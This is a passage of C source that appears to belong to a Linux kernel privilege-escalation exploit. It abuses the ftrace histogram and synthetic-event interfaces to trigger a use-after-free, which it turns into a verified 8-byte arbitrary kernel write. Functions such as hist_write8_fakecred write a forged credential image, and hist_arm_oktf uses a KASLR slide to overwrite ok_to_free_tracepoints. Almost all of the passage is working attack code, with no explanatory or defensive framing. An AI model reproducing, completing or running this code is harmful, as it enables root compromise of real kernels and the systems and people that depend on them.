        kread_after_fork();
        if (do_prep(name, T, V, cred_img, &p) == 0) {
            eff_v = p.V;
            (void)do_fire(&p);
            if (verify_target(T, eff_v, verify, &back) == 0) {
                wlog("[+] write %s: readback=%#llx verified\n", tag, back);
                status = 0;
                sh->last_pay = p.pay;
            } else {
                wlog("[!] write %s: readback=%#llx mismatch (want %#llx)\n",
                     tag, back, eff_v);
            }
        }
        kread_close_fds();
        if (write(fds[1], &status, 1) != 1) {
            /* parent gone */
        }
        close(fds[1]);
        if (status == 0) {
            for (;;)
                sleep(600); /* park: keeps the skb and fake structures alive */
        }
        _exit(1);
    }
    close(fds[1]);
    {
        struct pollfd pf = { .fd = fds[0], .events = POLLIN };
        int waited = 0;

        for (;;) {
            pr = poll(&pf, 1, 500);
            if (pr > 0)
                break;
            if (pr < 0 && errno == EINTR)
                continue;
            waited += 500;
            if (waited % 10000 == 0)
                wlog("[hist] write %s: waiting %dms for child\n", tag, waited);
            if (waited >= 180000) {
                wlog("[!] write %s: child stuck after %dms\n", tag, waited);
                break;
            }
        }
    }
    if (pr > 0)
        (void)read(fds[0], &res, 1);
    close(fds[0]);
    if (res == 0) {
        if (pay_out)
            *pay_out = sh->last_pay;
        return 0; /* child stays parked on purpose */
    }
    if (pr > 0)
        (void)waitpid(pid, NULL, 0);
    wlog("[!] write %s: failed\n", tag);
    return -1;
}

int hist_write8(unsigned long long T, unsigned long long V, const char *tag,
                int verify)
{
    return write8_common(T, V, tag, verify, NULL, NULL);
}

int hist_write8_fakecred(unsigned long long T, const unsigned char *cred_img,
                         unsigned long long *pay_out, const char *tag)
{
    return write8_common(T, 0, tag, VERIFY_EXACT, cred_img, pay_out);
}

int cve_leftover_check(void)
{
    static char buf[8192];

    if (rd_file(RSS, buf, sizeof(buf)) == 0 && strstr(buf, "cc_99235")) {
        wlog("[!] REFUSE: rss_stat still carries a cc_99235 trigger\n");
        wlog("[!]         reboot first (slide/profile are per boot anyway)\n");
        return -1;
    }
    return 0;
}

static int synth_cve_ok(void)
{
    char buf[4096];
    char *p;
    size_t nlen = strlen("cc_99235");

    if (rd_file(SYN, buf, sizeof(buf)) != 0)
        return 0;
    p = buf;
    while ((p = strstr(p, "cc_99235")) != NULL) {
        if ((p == buf || p[-1] == '\n') &&
            (p[nlen] == '\t' || p[nlen] == ' ') &&
            strstr(p, "int val"))
            return 1;
        p += nlen;
    }
    return 0;
}

int cve_prepare(void)
{
    clean_hbv_hist();
    (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");
    (void)wr_file(POW, "!hist:keys=common_pid:synthetic_val=val");
    (void)wr_file(SYN, "!cc_99235");
    if (wr_file(SYN, CVE_SYNTH) != 0 && !synth_cve_ok()) {
        wlog("[!] cannot create synthetic event '%s' errno=%d\n", CVE_SYNTH, errno);
        return -1;
    }
    /* Build hbv once in the parent so every forked write child inherits the
     * ready flag (no SYN scan per read). */
    kread_prepare();
    return 0;
}

int hist_arm_oktf(unsigned long long slide)
{
    unsigned long long addr = SYM_OK_TO_FREE + slide;
    unsigned long long v = 0, back = 0;

    if (!is_writable(addr, slide)) {
        wlog("[!] arm: target %#llx outside .data/.bss\n", addr);
        return -1;
    }
    if (kread64(addr, &v) != 0) {
        wlog("[!] arm: cannot read ok_to_free_tracepoints\n");
        return -1;
    }
    if ((v & 0xff) == 0) {
        wlog("[hist] arm: ok_to_free already 0 (0x%#llx)\n", v);
        return 0;
    }
    wlog("[hist] arm: ok_to_free=%#llx -> %#llx\n", v, v & ~0xffULL);
    if (hist_write8(addr, v & ~0xffULL, "arm", VERIFY_LOW_BYTE) != 0) {
        wlog("[!] arm: UAF write failed\n");
        return -1;
    }
    if (kread64(addr, &back) == 0)
        wlog("[+] arm: ok_to_free=%#llx (probes parked)\n", back);
    return 0;
}
